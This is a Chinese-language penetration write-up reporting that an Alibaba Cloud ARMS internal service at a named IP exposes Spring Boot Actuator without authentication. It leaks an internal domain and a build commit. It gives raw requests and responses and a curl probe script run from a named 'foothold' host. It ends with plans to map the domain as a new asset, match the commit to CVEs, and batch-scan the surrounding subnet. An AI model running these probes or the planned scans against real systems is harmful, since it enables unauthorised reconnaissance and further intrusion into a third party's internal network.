# 阿里云 ARMS 内网服务 Spring Boot Actuator 未鉴权（信息泄露）

## 结论
内网 `100.103.7.184:80` 为阿里云 ARMS 数据中心服务，Tengine/2.5.7 反代后的 Spring Boot 应用，
Actuator 未鉴权，匿名 200，泄露内部服务域名与构建版本。严重度 low（测绘/对版价值）。

- 自述内部域名：`arms-dc-sh-internal.aliyuncs.com`
- 构建：`branch=master`，`commit=312d789`，`time=30.12.2021 @ 19:38:20 CST`
- 开放端点：`/actuator`、`/actuator/health`、`/actuator/info`
- 未开放：`env` / `metrics` / `threaddump` / `heapdump` / `loggers` / `configprops` / `mappings` / `beans` / `jolokia`

## 前置条件
1. 能从云内网/VPC 到达 `100.103.7.184:80`（本例立足点 106.14.253.125 可直连）。
2. 无需任何凭据、Cookie 或 Header。
3. curl 必须带 `--noproxy '*'`。

## 复现步骤与实测回显

### 1) actuator 根 —— 泄露内部服务域名
```http
GET /actuator HTTP/1.1
Host: 100.103.7.184
Connection: close
```
```http
HTTP/1.1 200
Content-Type: application/vnd.spring-boot.actuator.v3+json

{"_links":{
  "self":{"href":"http://arms-dc-sh-internal.aliyuncs.com/actuator","templated":false},
  "health":{"href":"http://arms-dc-sh-internal.aliyuncs.com/actuator/health",...},
  "info":{"href":"http://arms-dc-sh-internal.aliyuncs.com/actuator/info",...}
}}
```
`self.href` 里就是内部服务域名，可直接当新资产继续测绘。

### 2) health —— 证明是存活服务而非诱饵页
```http
GET /actuator/health HTTP/1.1
Host: 100.103.7.184
```
```http
HTTP/1.1 200

{"status":"UP","groups":["liveness","readiness"]}
```

### 3) info —— 构建分支与精确 commit
```http
GET /actuator/info HTTP/1.1
Host: 100.103.7.184
```
```http
HTTP/1.1 200

{"git":{"branch":"master","commit":{"id":"312d789","time":"30.12.2021 @ 19:38:20 CST"}}}
```
拿到 commit 后可对内部 git 或公开仓库对版，确定依赖版本与对应 CVE 面。

### 4) 基线 / 反代指纹
```http
GET / HTTP/1.1
Host: 100.103.7.184
```
```http
HTTP/1.1 404
Server: Tengine/2.5.7_20220713195920

{"timestamp":"...","status":404,"path":"/"}
```
根路径 404 JSON 是 Tengine 反代 + Spring Boot 的正常表现。

## 一键探测脚本
```bash
T=http://100.103.7.184
curl -sS -m3 --noproxy '*' -i "$T/actuator"        | head -40
curl -sS -m3 --noproxy '*'     "$T/actuator/health"
echo
curl -sS -m3 --noproxy '*'     "$T/actuator/info"
echo
for p in env metrics threaddump heapdump loggers configprops mappings beans jolokia/list; do
  printf '%-14s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' -m3 --noproxy '*' "$T/actuator/$p"
done
```

## 判据
- 200 且 body 含 `_links` + `self.href` → Actuator 未鉴权成立。
- `/actuator/health` 200 `status:UP` → 真实存活的 Spring Boot（不是静态诱饵）。
- `/actuator/info` 回 `git.commit.id` → 可精确定版。
- 其余端点 404 → 只暴露 health/info，到此为止，不再投入。

## 失败/误判常见原因
- 忘了 `--noproxy '*'`：本机 HTTP 代理按 Host 分流，会造出假 200 或假 404。
- 只打 `/actuator/health` 得 401/403 就放弃：应先确认是否需要 path 前缀（如 `/xxx/actuator`）。
- 404 返回大 HTML → SPA/网关兜底页，不是 actuator。
- `/` 404 不代表服务不存在，Actuator 挂在根路径下、业务在别的前缀。

## 后续可做的事
1. 把 `arms-dc-sh-internal.aliyuncs.com` 记入资产，做 DNS/证书/同网段反查。
2. 用 commit `312d789` 对版源码，找对应版本已知问题。
3. 在 VPC 内对该 C 段做 actuator 指纹批量扫描（`/actuator/health` 200 + `{"status":"UP"`）。
